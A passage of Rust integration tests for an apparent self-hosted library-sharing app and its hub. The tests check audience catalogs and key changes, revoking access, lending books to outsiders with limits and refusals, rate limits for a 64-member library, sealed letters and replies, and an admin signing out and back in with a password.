    let grant = open_answer(&olga.one_time, &olga.binding(&library), &inbox[0])
        .unwrap()
        .grant
        .unwrap();
    assert_eq!(grant.audience.len(), 1);
    assert_eq!(grant.audience[0].key_id, 1);
    // The grant came in the round; the audience catalog follows by the next.
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let (header, _, entries) =
        read_audience(&hub, &library, &grant.read_token, &grant.audience).await;
    assert_eq!(header.key_id, 1);
    // Only the folder shown to other libraries; no publication ids.
    assert_eq!(titles(&entries), ["Alpha", "Gamma"]);
    assert!(entries.iter().all(|e| e.publication.is_none()));
    // The members' catalog is still the Showcase's, and both live side by side.
    let (_, _, members) = read_catalog(&hub, &lib, &phone.token).await;
    assert_eq!(titles(&members), ["Alpha", "Beta"]);
    lib.sync().await;
    assert_eq!(
        hub.audience_blob(&grant.read_token, "index").await.0,
        StatusCode::OK,
        "the members' clean-up leaves the audience catalog"
    );
    // A member's device does not read the audience catalog.
    assert_eq!(
        hub.catalog_blob(&phone.token, "a/index").await.0,
        StatusCode::NOT_FOUND
    );

    // Change audience key: the person gets the new generation under the grant key,
    // then the catalog is sealed again under it.
    let page = lib.get("/dashboard/readers").await;
    assert!(page.body.contains("Change audience key"), "{}", page.body);
    let changed = lib
        .post("/dashboard/readers", &[("action", "change-audience-key")])
        .await;
    assert_eq!(changed.location(), "/dashboard/readers?done=audience");
    assert!(audience::change_pending(&lib.userdata.lock()).unwrap());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(!audience::change_pending(&lib.userdata.lock()).unwrap());
    let grant_key = grant.key().unwrap();
    let messages: Vec<_> = (olga.inbox(&hub).await.iter())
        .filter_map(|d| {
            open_message(&grant_key, library.as_bytes(), olga_account.as_bytes(), d).ok()
        })
        .collect();
    assert_eq!(messages.len(), 1);
    assert_eq!(messages[0].kind, AUDIENCE_KEY);
    let second = messages[0].audience().unwrap();
    assert_eq!(second.key_id, 2);
    let mut held = grant.audience.clone();
    held.push(second);
    let (header, _, entries) = read_audience(&hub, &library, &grant.read_token, &held).await;
    assert_eq!(header.key_id, 2);
    assert_eq!(titles(&entries), ["Alpha", "Gamma"]);

    // Remove access: the read token fails at once, and with the last grant the
    // audience catalog goes from the hub.
    assert!(access::remove_access(&lib.userdata.lock(), &olga_account).unwrap());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(
        hub.audience_blob(&grant.read_token, "index").await.0,
        StatusCode::UNAUTHORIZED
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let (_, listed) = hub.api(Method::GET, "catalog", Some(&token), None).await;
    assert!(!listed.to_string().contains("\"a/"), "{listed}");
    let (_, _, members) = read_catalog(&hub, &lib, &phone.token).await;
    assert_eq!(titles(&members), ["Alpha", "Beta"]);
}

/// Sharing books with people granted access (V3 Phase 52): a request while the
/// library does not share is answered **Cannot share** `off`; with the switch on, a
/// book of a folder shown to other libraries comes as a copy on the hub, read with the
/// read token and opened with the book key the message carries; a second request for
/// the same book reuses the copy; the person's books of the day, a book of another
/// folder and a request from someone without access are refused or dropped.
#[tokio::test]
async fn books_are_shared_with_people_granted_access() {
    use shelfgauge::hub_client::{access, sharing};
    use shelfgauge::publication::BookKey;
    use shelfgauge::publication::format::{BlobPath, KeyHeader, PublicationId};
    use shelfgauge_core::access::{LENT_BOOK, Message, RECEIPT, open_answer, open_message};

    let hub = TestHub::start_with(|c| {
        c.libraries.probation_days = 0;
        c.lending.outsiders = true;
        c.lending.book_requests_per_day = 6;
    })
    .await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    let library = lib.hub_library().library_id;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    open_folder(&lib, "sf", true).await;
    lib.post(
        "/settings/hub",
        &[("action", "mode"), ("mode", "on_request")],
    )
    .await;
    lib.post(
        "/showcase",
        &[("path", "closed"), ("open", "1"), ("scope", "audience")],
    )
    .await;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let (olga_token, olga_account) = outsider(&hub, "brothers", "olga").await;
    let olga = Asker::new(&olga_token, olga_account, "o1");
    let (status, json) = olga.ask(&hub, &library, "Olga").await;
    assert_eq!(status, StatusCode::OK, "{json}");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(access::decide(&lib.userdata.lock(), "o1", access::Decision::Allow).unwrap());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let grant = open_answer(
        &olga.one_time,
        &olga.binding(&library),
        &olga.inbox(&hub).await[0],
    )
    .unwrap()
    .grant
    .unwrap();
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let (_, _, entries) = read_audience(&hub, &library, &grant.read_token, &grant.audience).await;
    let (alpha, gamma) = (entries[0].id.to_string(), entries[1].id.to_string());
    let (_, _, members) = read_catalog(&hub, &lib, &phone.token).await;
    let beta = members[1].id.to_string();
    let grant_key = grant.key().unwrap();
    let messages = |inbox: Vec<Vec<u8>>| -> Vec<Message> {
        let mut list: Vec<Message> = (inbox.iter())
            .filter_map(|d| {
                open_message(&grant_key, library.as_bytes(), olga_account.as_bytes(), d).ok()
            })
            .collect();
        list.sort_by_key(|m| m.n);
        list
    };

    // The library does not share yet: Cannot share, off.
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body
            .contains("Share books with people who have access"),
        "{}",
        page.body
    );
    assert_eq!(
        olga.ask_book(&hub, &library, &alpha, "b1").await.0,
        StatusCode::OK
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let receipt = messages(olga.inbox(&hub).await).pop().unwrap();
    assert_eq!(receipt.kind, RECEIPT);
    let receipt = receipt.as_receipt().unwrap();
    assert_eq!(
        (receipt.request.as_str(), receipt.reason.as_deref()),
        ("b1", Some("off"))
    );

    // Switched on, two books a day.
    let saved = lib
        .post(
            "/settings/hub",
            &[
                ("action", "sharing"),
                ("enabled", "on"),
                ("books_per_day", "2"),
                ("copy_days", "3"),
            ],
        )
        .await;
    assert_eq!(saved.location(), "/settings/hub?done=sharing");

    // With the catalog only (V3 Phase 56.4) no book comes, until an admin allows books.
    let account = olga_account.to_string();
    let allow_books = [("action", "allow-books"), ("account", account.as_str())];
    assert_eq!(
        lib.post("/dashboard/readers", &allow_books).await.status,
        StatusCode::NOT_FOUND,
        "nothing to allow: an admin's Allow gives books"
    );
    (lib.userdata.lock())
        .execute("UPDATE hub_grants SET books = 0, origin = 'automatic'", [])
        .unwrap();
    assert_eq!(
        olga.ask_book(&hub, &library, &alpha, "b0").await.0,
        StatusCode::OK
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let all = messages(olga.inbox(&hub).await);
    assert!(all.iter().all(|m| m.kind != LENT_BOOK), "{all:?}");
    let refused = (all.iter().filter_map(|m| m.as_receipt()))
        .find(|r| r.request == "b0")
        .unwrap();
    assert_eq!(refused.reason.as_deref(), Some("not-allowed"));
    let page = lib.get("/dashboard/readers").await.body;
    assert!(
        page.contains("given automatically · the catalog only, no books"),
        "{page}"
    );
    let allowed = lib.post("/dashboard/readers", &allow_books).await;
    assert_eq!(allowed.location(), "/dashboard/readers?done=books");
    let page = lib.get("/dashboard/readers").await.body;
    assert!(!page.contains("value=\"allow-books\""), "{page}");
    let log = lib.get("/dashboard/log").await.body;
    assert!(
        log.contains("allowed books to a reader from another library"),
        "{log}"
    );

    assert_eq!(
        olga.ask_book(&hub, &library, &alpha, "b2").await.0,
        StatusCode::OK
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let all = messages(olga.inbox(&hub).await);
    // The receipt `seen`, then the book under a record of its own (a device's late
    // deletion of the receipt it took never deletes the book).
    let books: Vec<_> = all.iter().filter(|m| m.kind == LENT_BOOK).collect();
    assert_eq!(books.len(), 1, "{all:?}");
    let seen = all
        .iter()
        .find(|m| m.as_receipt().is_some_and(|r| r.request == "b2"))
        .unwrap();
    let receipt = seen.as_receipt().unwrap();
    assert_eq!((receipt.state.as_str(), receipt.reason), ("seen", None));
    assert!(books[0].n > seen.n, "the book after the receipt");
    let lent = books[0].as_lent_book().unwrap();
    assert_eq!(
        (lent.request.as_str(), lent.title.as_str()),
        ("b2", "Alpha")
    );
    assert_eq!(lent.book, alpha);
    // The copy is read with the read token alone and opens with the key sent.
    let (status, manifest) = hub
        .lent_blob(&grant.read_token, &lent.publication, "manifest")
        .await;
    assert_eq!(status, StatusCode::OK);
    let header = KeyHeader::decode(
        shelfgauge::publication::format::Envelope::parse(&manifest)
            .unwrap()
            .header,
    )
    .unwrap();
    assert!(header.is_audience());
    assert_eq!(header.key_owner, library.to_string());
    let id: PublicationId = lent.publication.parse().unwrap();
    let key = BookKey::new(
        URL_SAFE_NO_PAD
            .decode(&lent.book_key)
            .unwrap()
            .try_into()
            .unwrap(),
    );
    shelfgauge::publication::open(&id, &key, BlobPath::Manifest, &manifest, 1 << 24).unwrap();
    // The members' sync and its clean-up leave the shared copy alone.
    lib.sync().await;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(
        hub.lent_blob(&grant.read_token, &lent.publication, "manifest")
            .await
            .0,
        StatusCode::OK,
        "the members' clean-up leaves a shared copy"
    );
    // A member's device does not read it (members get their library's own copies).
    let (status, _) = hub
        .api(
            Method::GET,
            &format!("pub/{}/manifest", lent.publication),
            Some(&phone.token),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::NOT_FOUND);
    assert_eq!(
        sharing::on_hub(&lib.userdata.lock(), shelfgauge::annotations::now())
            .unwrap()
            .len(),
        1
    );

    // The same book again: the copy on the hub is given again.
    assert_eq!(
        olga.ask_book(&hub, &library, &alpha, "b3").await.0,
        StatusCode::OK
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let again = messages(olga.inbox(&hub).await)
        .into_iter()
        .filter_map(|m| m.as_lent_book())
        .find(|b| b.request == "b3")
        .unwrap();
    assert_eq!(again.publication, lent.publication);

    // A third book today: Cannot share, limit; a book of a folder not shown to other
    // libraries: closed.
    assert_eq!(
        olga.ask_book(&hub, &library, &gamma, "b4").await.0,
        StatusCode::OK
    );
    assert_eq!(
        olga.ask_book(&hub, &library, &beta, "b5").await.0,
        StatusCode::OK
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let reasons: Vec<(String, Option<String>)> = messages(olga.inbox(&hub).await)
        .into_iter()
        .filter_map(|m| m.as_receipt())
        .filter(|r| r.request == "b4" || r.request == "b5")
        .map(|r| (r.request, r.reason))
        .collect();
    assert_eq!(
        reasons,
        [
            ("b4".to_owned(), Some("limit".to_owned())),
            ("b5".to_owned(), Some("closed".to_owned()))
        ]
    );

    // Someone without access: dropped unanswered.
    let (eve_token, eve_account) = outsider(&hub, "others", "eve").await;
    let eve = Asker::new(&eve_token, eve_account, "e1");
    assert_eq!(
        eve.ask_book(&hub, &library, &alpha, "e1").await.0,
        StatusCode::OK
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(eve.inbox(&hub).await.is_empty());
    assert!(
        sharing::asked(&lib.userdata.lock(), shelfgauge::annotations::now())
            .unwrap()
            .is_empty()
    );
}

/// Every reason a library gives for not sharing a book has words of its own in the reader
/// and in the automatic letter (all but `failed`, the general one), and the reader offers
/// **Ask again** unless the book is closed: an admin may allow books later.
#[test]
fn every_refusal_of_a_book_has_its_words() {
    use shelfgauge::hub_client::auto_letters::reason_text;
    use shelfgauge_core::access::SHARE_REFUSALS;

    let reader = include_str!("../assets/hub/showcase.js");
    for reason in SHARE_REFUSALS.iter().filter(|r| **r != "failed") {
        assert!(reader.contains(&format!("case \"{reason}\":")), "{reason}");
        assert_ne!(reason_text(reason), reason_text("failed"), "{reason}");
    }
    assert!(SHARE_REFUSALS.contains(&"not-allowed"));
    let offered = r#"if (!(state === "refused" && reason === "closed")) {"#;
    assert_eq!(reader.matches(offered).count(), 2);
}

/// V3 Phase 56.12: a library of 64 people on a hub that allows it. The profile limit is
/// the hub's largest `max_members`; a quiet round makes a few calls per account, far
/// from the library's `requests_per_minute`; the pages list everyone.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_library_of_64_people_syncs_within_the_hubs_limits() {
    use shelfgauge::hub::config::HubConfig;
    use shelfgauge::profiles::MAX_PROFILES;
    assert_eq!(MAX_PROFILES as u64, shelfgauge::hub::MAX_LIBRARY_ACCOUNTS);
    let hub = TestHub::start_with(|c| {
        c.libraries.max_members = 64;
        c.libraries.invites_per_day = 0;
        c.libraries.probation_days = 0;
        c.limits.public_requests_per_hour = 100_000;
    })
    .await;
    let lib = Lib::registered(&hub).await;
    for n in 2..=MAX_PROFILES {
        let (_, secret, one_time) = lib.invite_someone(&hub, &format!("Reader {n}")).await;
        hub.redeem(&secret, &one_time, &format!("reader{n}")).await;
    }
    let refused = lib
        .post(
            "/settings/profiles",
            &[("name", "One more"), ("hub_invite", "1")],
        )
        .await;
    assert_ne!(refused.status, StatusCode::OK);
    assert_eq!(lib.value::<i64>("SELECT count(*) FROM profiles"), 64);

    let (url, seen) = recording_hub(&hub, None).await;
    point_at(&lib, &url);
    let started = std::time::Instant::now();
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let calls = seen.lock().unwrap().len();
    println!(
        "a round of 64 accounts: {calls} calls, {:?}",
        started.elapsed()
    );
    let per_minute = HubConfig::default().limits.requests_per_minute as usize;
    assert!(calls >= 64 && calls < per_minute / 2, "{calls} calls");
    let joined: i64 = lib.value("SELECT count(*) FROM hub_accounts WHERE account_id IS NOT NULL");
    assert_eq!(joined, 64);
    let page = lib.get("/settings/profiles").await;
    assert!(page.body.contains("Reader 64"), "{}", page.status);
}

/// Letters to the library (V3 Phase 53): taken out of its mailbox in its session and
/// kept in `hub_letters`, shown on Dashboard → Letters, answered there with **Reply**;
/// the reply goes out in the next round, sealed to the writer's mail key, and opens
/// on their side as the library's, by a person.
#[tokio::test]
async fn the_library_reads_letters_and_replies_to_them() {
    use shelfgauge::hub_client::letters;
    use shelfgauge_core::card::Found;
    use shelfgauge_core::mail::{Envelope, From, Letter, mail_key, open, seal};

    let hub = TestHub::start_with(|c| {
        c.libraries.probation_days = 0;
        c.mail.max_letter_bytes = 4096;
    })
    .await;
    let lib = Lib::registered(&hub).await;
    shelfgauge::hub_client::library_keys::set_card_mode(&lib.userdata.lock(), true).unwrap();
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let library = lib.hub_library().library_id;

    // Olga of another library, with a device and a mail key.
    let (status, created) = hub
        .api(
            Method::POST,
            "libraries",
            None,
            Some(serde_json::json!({
                "handle": "brothers", "owner_name": "olga", "invite": hub.invite(),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{created}");
    let brothers = created["token"].as_str().unwrap().to_owned();
    let (_, pairing) = hub
        .api(
            Method::POST,
            "pairings",
            Some(&brothers),
            Some(serde_json::json!({ "payload": "c2xvdHM" })),
        )
        .await;
    let (_, paired) = hub
        .api(
            Method::POST,
            "pair",
            None,
            Some(serde_json::json!({ "secret": pairing["secret"] })),
        )
        .await;
    let olga = paired["token"].as_str().unwrap().to_owned();
    let account: shelfgauge::hub::AccountId = paired["account"].as_str().unwrap().parse().unwrap();
    let personal = [9u8; 32];
    let olga_key = mail_key(&personal);
    let (status, json) = hub
        .api(
            Method::PUT,
            "mail/key",
            Some(&olga),
            Some(serde_json::json!({
                "generation": 1, "public": URL_SAFE_NO_PAD.encode(olga_key.public()),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT, "{json}");
    let (_, found) = hub
        .api(
            Method::POST,
            "lookup",
            Some(&olga),
            Some(serde_json::json!({ "address": "home" })),
        )
        .await;
    let keys = serde_json::from_value::<Found>(found)
        .unwrap()
        .keys
        .unwrap();

    // The writer claims a time a year ahead: the library goes by the hub's.
    let letter = |id: &str, text: &str| Letter {
        id: id.into(),
        at: shelfgauge::annotations::now() + 365 * 86_400,
        from: From {
            name: "Olga".into(),
            extra: Default::default(),
        },
        text: text.into(),
        attachments: vec![serde_json::json!({
            "type": "book", "title": "Moby-Dick", "authors": "Melville",
        })],
        auto: false,
        by_person: false,
        reply_to: None,
        quote: None,
        group: None,
        extra: Default::default(),
    };
    let write = |id: &str, sealed: Vec<u8>| {
        let body = serde_json::json!({
            "to": library.to_string(), "library": true, "id": id,
            "generation": keys.generation, "from_generation": 1,
            "data": URL_SAFE_NO_PAD.encode(sealed),
        });
        let (hub, olga) = (&hub, olga.clone());
        async move {
            let (status, json) = hub.api(Method::POST, "mail", Some(&olga), Some(body)).await;
            assert_eq!(status, StatusCode::OK, "{json}");
        }
    };
    let sealed = |id: &str, recipient: &shelfgauge::hub::AccountId| {
        seal(
            &olga_key,
            &keys.mail.0,
            keys.generation,
            &Envelope {
                sender: account.as_bytes(),
                recipient: recipient.as_bytes(),
            },
            &letter(id, "Do you have Moby-Dick?"),
            [3; 32],
        )
        .unwrap()
    };
    // One sealed for another recipient does not open: deleted on the hub, not kept.
    let reply_of = |text: String| {
        let (lib, account) = (&lib, account.to_string());
        async move {
            let form = [("action", "reply"), ("account", &account), ("text", &text)];
            lib.post("/dashboard/letters", &form).await
        }
    };
    write("bad", sealed("bad", &account)).await;
    write("q1", sealed("q1", &library)).await;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let conversations =
        letters::conversations(&lib.userdata.lock(), 30, shelfgauge::annotations::now()).unwrap();
    assert_eq!(conversations.len(), 1);
    let c = &conversations[0];
    assert_eq!(
        (
            c.correspondent,
            c.address.as_str(),
            c.name.as_str(),
            c.may_reply
        ),
        (account, "olga.brothers", "Olga", true)
    );
    assert_eq!(c.letters.len(), 1);
    assert_eq!(c.letters[0].text, "Do you have Moby-Dick?");
    assert!(c.letters[0].at <= shelfgauge::annotations::now());
    // Past the reply allowance by the hub's time, not by the letter's claim.
    let later = letters::conversations(
        &lib.userdata.lock(),
        30,
        shelfgauge::annotations::now() + 31 * 86_400,
    )
    .unwrap();
    assert!(!later[0].may_reply);
    // Both are gone from the mailbox (the reply allowance stays on the hub).
    let (_, pulled) = hub
        .api(
            Method::GET,
            "library/mailbox?since=0",
            Some(lib.hub_library().token.as_str()),
            None,
        )
        .await;
    assert!(
        (pulled["records"].as_array().unwrap().iter()).all(|r| r["data"].is_null()),
        "{pulled}"
    );
    assert_eq!(
        letters::unanswered(&lib.userdata.lock(), 30, shelfgauge::annotations::now()).unwrap(),
        1
    );

    // The page shows it with the writer's full address, and the attachment in words.
    assert_eq!(tab_count(&lib).await, Some(1));
    let at = format!("/dashboard/letters?show=waiting&with={account}");
    let list = lib.get("/dashboard/letters").await.body;
    assert!(
        list.contains(&at.replace('&', "&#38;")) && list.contains("class=\"letters-unread\""),
        "{list}"
    );
    let page = lib.get(&at).await;
    assert_eq!(page.status, StatusCode::OK);
    assert!(
        page.body.contains("Do you have Moby-Dick?"),
        "{}",
        page.body
    );
    assert!(page.body.contains("olga.brothers@"), "{}", page.body);
    assert!(page.body.contains("A book: Moby-Dick by Melville"));
    // Opened: read, for every admin.
    let list = lib.get("/dashboard/letters").await.body;
    assert!(!list.contains("class=\"letters-unread\""), "{list}");
    // The search looks in all letters and at what came with them.
    let found = lib.get("/dashboard/letters?q=MELVILLE+have").await.body;
    assert!(
        found.contains("Found in 1 conversation.") && found.contains("#letter-"),
        "{found}"
    );
    let nothing = lib.get("/dashboard/letters?q=dracula").await.body;
    assert!(nothing.contains("Nothing found."), "{nothing}");
    // No reply needed: out of Waiting and of the number, and back.
    let row: i64 = lib.value("SELECT id FROM hub_letters");
    let mark = |action: &'static str| {
        let (account, row) = (account.to_string(), row.to_string());
        let lib = &lib;
        async move {
            lib.post(
                "/dashboard/letters",
                &[
                    ("action", action),
                    ("account", &account),
                    ("upto", &row),
                    ("show", "waiting"),
                ],
            )
            .await
        }
    };
    let marked = mark("no-reply").await;
    assert_eq!(marked.location(), format!("{at}&done=no-reply"));
    assert_eq!(tab_count(&lib).await, None);
    let list = lib.get("/dashboard/letters?show=waiting").await.body;
    assert!(list.contains("No one waits for a reply."), "{list}");
    let back = mark("waiting").await;
    assert_eq!(back.location(), format!("{at}&done=waiting"));
    assert_eq!(tab_count(&lib).await, Some(1));
    // A refused reply is shown again with its text: here for a letter to quote that is
    // not in the conversation.
    let gone = lib
        .post(
            "/dashboard/letters",
            &[
                ("action", "reply"),
                ("account", &account.to_string()),
                ("text", "Yes, <we> have it."),
                ("quote", "999"),
            ],
        )
        .await;
    assert_eq!(gone.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(
        gone.body
            .contains("The letter you quoted is no longer here.")
            && gone.body.contains("Yes, &#60;we&#62; have it.</textarea>"),
        "{}",
        gone.body
    );
    // An empty reply is refused.
    let empty = lib
        .post(
            "/dashboard/letters",
            &[
                ("action", "reply"),
                ("account", &account.to_string()),
                ("text", " "),
            ],
        )
        .await;
    assert_eq!(empty.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(
        empty.body.contains("Write something first."),
        "{}",
        empty.body
    );
    // Longer than this hub takes (V3 Phase 56.12): said on the page, nothing is kept.
    let long = reply_of("word ".repeat(1000)).await;
    assert_eq!(long.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(
        long.body
            .contains("too long for the library&#39;s hub: shorten it"),
        "{}",
        long.body
    );
    assert!(!letters::has_work(&lib.userdata.lock()).unwrap());
    // Olga's key changes before the reply goes out: refused as stale, the library asks
    // the hub for her key now (it may: she wrote) and seals the reply again.
    let olga_key = mail_key(&[10u8; 32]);
    let (status, _) = hub
        .api(
            Method::PUT,
            "mail/key",
            Some(&olga),
            Some(serde_json::json!({
                "generation": 2, "public": URL_SAFE_NO_PAD.encode(olga_key.public()),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT);
    let replied = lib
        .post(
            "/dashboard/letters",
            &[
                ("action", "reply"),
                ("account", &account.to_string()),
                ("text", "Yes, we have it."),
                ("quote", &row.to_string()),
                ("show", "waiting"),
            ],
        )
        .await;
    assert_eq!(replied.location(), format!("{at}&done=replied"));
    assert_eq!(tab_count(&lib).await, None);
    assert!(letters::has_work(&lib.userdata.lock()).unwrap());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(!letters::has_work(&lib.userdata.lock()).unwrap());
    assert_eq!(
        letters::unanswered(&lib.userdata.lock(), 30, shelfgauge::annotations::now()).unwrap(),
        0
    );
    let sent: Option<i64> = lib.value("SELECT sent_at FROM hub_letters WHERE direction = 'out'");
    assert!(sent.is_some());

    // Olga's device pulls it stamped as the library's and opens it.
    let (_, synced) = hub
        .api(Method::GET, "sync?since=0", Some(&olga), None)
        .await;
    let record = (synced["records"].as_array().unwrap().iter())
        .find(|r| r["kind"] == "mail" && !r["data"].is_null())
        .expect("the reply")
        .clone();
    assert_eq!(record["stamp"]["kind"], "library");
    let stamp_letter = record["stamp"]["letter"].as_str().unwrap();
    let data = URL_SAFE_NO_PAD
        .decode(record["data"].as_str().unwrap())
        .unwrap();
    let opened = open(
        &olga_key,
        &keys.mail.0,
        &Envelope {
            sender: library.as_bytes(),
            recipient: account.as_bytes(),
        },
        stamp_letter,
        &data,
    )
    .unwrap();
    assert_eq!(opened.text, "Yes, we have it.");
    assert!(opened.by_person && !opened.auto);
    assert_eq!(opened.reply_to.as_deref(), Some("q1"));
    assert_eq!(opened.quote.as_deref(), Some("Do you have Moby-Dick?"));
    assert_eq!(opened.from.name, lib.state.config().hub.instance_name);

    // Delete one letter here (the library's copy only), then the whole conversation.
    let reply_row: i64 = lib.value("SELECT id FROM hub_letters WHERE direction = 'out'");
    let deleted = lib
        .post(
            "/dashboard/letters",
            &[("action", "delete"), ("letter", &reply_row.to_string())],
        )
        .await;
    assert!(
        deleted.location().ends_with("?done=deleted"),
        "{}",
        deleted.location()
    );
    assert_eq!(lib.value::<i64>("SELECT count(*) FROM hub_letters"), 1);
    // Without the reply the letter counts as unanswered again.
    assert_eq!(tab_count(&lib).await, Some(1));
    // Past the time to reply nobody can answer it: it no longer counts.
    let later = shelfgauge::annotations::now() + 31 * 86_400;
    assert_eq!(
        letters::unanswered(&lib.userdata.lock(), 30, later).unwrap(),
        0
    );
    assert_eq!(
        letters::unanswered(&lib.userdata.lock(), 30, shelfgauge::annotations::now()).unwrap(),
        1
    );
    let deleted = lib
        .post(
            "/dashboard/letters",
            &[("action", "delete-all"), ("account", &account.to_string())],
        )
        .await;
    assert!(
        deleted.location().ends_with("?done=deleted"),
        "{}",
        deleted.location()
    );
    assert_eq!(lib.value::<i64>("SELECT count(*) FROM hub_letters"), 0);
    assert_eq!(tab_count(&lib).await, None);
    // No letter, no reply.
    let none = lib
        .post(
            "/dashboard/letters",
            &[
                ("action", "reply"),
                ("account", &account.to_string()),
                ("text", "Hi"),
            ],
        )
        .await;
    assert!(
        none.body
            .contains("The library replies only to a letter it got."),
        "{}",
        none.body
    );
}

/// The admin log's newest entries as `act: detail`.
fn admin_acts(lib: &Lib) -> Vec<String> {
    shelfgauge::profiles::admin_log::recent(&lib.userdata.lock(), 50)
        .unwrap()
        .into_iter()
        .map(|e| format!("{}: {}", e.act, e.detail))
        .collect()
}

/// This computer as a person's device (V3 Phase 53.4): the first admin sets a first
/// password here, stops using the computer as their device (the key goes), is refused
/// with a wrong password and signs in again with the right one, getting the same
/// personal key; with a password every change here asks for it.
#[tokio::test]
async fn the_first_admin_leaves_this_computer_and_signs_in_again() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let before = lib.account().unwrap();
    let personal = before.personal.clone().expect("made at the registration");
    // Explore's Next steps (V3 Phase 56.10) follow what is done.
    let done = async |n: u8| {
        let page = lib.get("/explore").await.body;
        assert!(
            page.contains(&format!("Next steps: {n} of 5 done")),
            "{page}"
        );
    };
    done(1).await;
    let page = lib.get("/profile/devices").await;
    assert!(page.body.contains("(this computer)"), "{}", page.body);
    assert!(!page.body.contains("hub-pair-current"), "{}", page.body);
    // The password and the code are on My profile (V3 Phase 56.9).
    assert!(!page.body.contains("value=\"password\""), "{}", page.body);
    assert!(page.body.contains("href=\"/profile#hub-password\""));
    let page = lib.get("/profile").await;
    for part in ["id=\"hub-password-input\"", "Make my recovery code"] {
        assert!(page.body.contains(part), "{part}: {}", page.body);
    }

    const PASSWORD: &str = "correct horse battery";
    let set = lib
        .post(
            "/profile/devices",
            &[
                ("action", "password"),
                ("password", PASSWORD),
                ("repeat", PASSWORD),
            ],
        )
        .await;
    assert_eq!(set.location(), "/profile?done=hub-password", "{}", set.body);
    let page = lib.get("/profile/devices").await;
    assert!(page.body.contains("hub-pair-current"), "{}", page.body);
    // Refusals and the code open their row there.
    let wrong = lib
        .post(
            "/profile/devices",
            &[("action", "recovery"), ("current", "wrong horse")],
        )
        .await;
    assert_eq!(wrong.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(
        wrong.body.contains("<h1>My profile</h1>")
            && wrong.body.contains("id=\"hub-recovery\" open")
            && wrong.body.contains("not your hub password"),
        "{}",
        wrong.body
    );
    done(2).await;
    // The first password is set once: then only with the current one.
    let device_token = before.device.as_ref().unwrap().1.as_str().to_owned();
    let (status, _) = hub
        .api(
            Method::PUT,
            "password/first",
            Some(&device_token),
            Some(common::hub::password_body(4, &before.key)),
        )
        .await;
    assert_eq!(status, StatusCode::CONFLICT);
    // With a password, pairing asks for it.
    let pair = lib.post("/profile/devices", &[("action", "pair")]).await;
    assert!(pair.body.contains("enter it to do this"), "{}", pair.body);
    let pair = lib
        .post(
            "/profile/devices",
            &[("action", "pair"), ("current", "wrong horse")],
        )
        .await;
    assert!(pair.body.contains("not your hub password"), "{}", pair.body);
    let pair = lib
        .post(
            "/profile/devices",
            &[("action", "pair"), ("current", PASSWORD)],
        )
        .await;
    assert_eq!(pair.status, StatusCode::OK);
    assert!(
        pair.body.contains(&format!("{}/pair#", hub.url)),
        "{}",
        pair.body
    );

    let left = lib.post("/profile/devices", &[("action", "leave")]).await;
    assert_eq!(left.location(), "/profile/devices?done=left");
    let gone = lib.account().unwrap();
    assert!(!gone.on_this_computer && gone.device.is_none() && gone.personal.is_none());
    assert!(gone.on_hub(), "the account stays");
    let page = lib.get("/profile").await;
    assert!(
        (page.body).contains("You are not signed in to the hub on this computer.")
            && !page.body.contains("id=\"hub-password-input\""),
        "{}",
        page.body
    );
    let page = lib.get("/profile/devices").await;
    assert!(
        page.body.contains("Sign in to the hub on this computer"),
        "{}",
        page.body
    );
    let wrong = lib
        .post(
            "/profile/devices",
            &[("action", "here"), ("password", "wrong horse")],
        )
        .await;
    assert!(
        wrong.body.contains("not your hub password"),
        "{}",
        wrong.body
    );
    let signed = lib
        .post(
            "/profile/devices",
            &[("action", "here"), ("password", PASSWORD)],
        )
        .await;
    assert_eq!(
        signed.location(),
        "/profile/devices?done=here",
        "{}",
        signed.body
    );
    let again = lib.account().unwrap();
    assert!(again.on_this_computer && again.device.is_some());
    assert_eq!(again.personal, Some(personal));

    // A recovery code and a new password, each with the current one.
    let code = lib
        .post(
            "/profile/devices",
            &[("action", "recovery"), ("current", PASSWORD)],
        )
        .await;
    assert_eq!(code.status, StatusCode::OK, "{}", code.body);
    assert!(
        code.body.contains("Your new recovery code"),
        "{}",
        code.body
    );
    done(3).await;
    // After a restart the hub says it with the next sync, to this device alone.
    let account = lib.account().unwrap();
    let url = shelfgauge::hub_client::HubUrl::parse(&hub.url).unwrap();
    let token = account.device.unwrap().1;
    let told = tokio::task::spawn_blocking(move || {
        shelfgauge::hub_client::HubClient::new(url).account_secrets(&token)
    })
    .await
    .unwrap()
    .unwrap();
    assert_eq!(
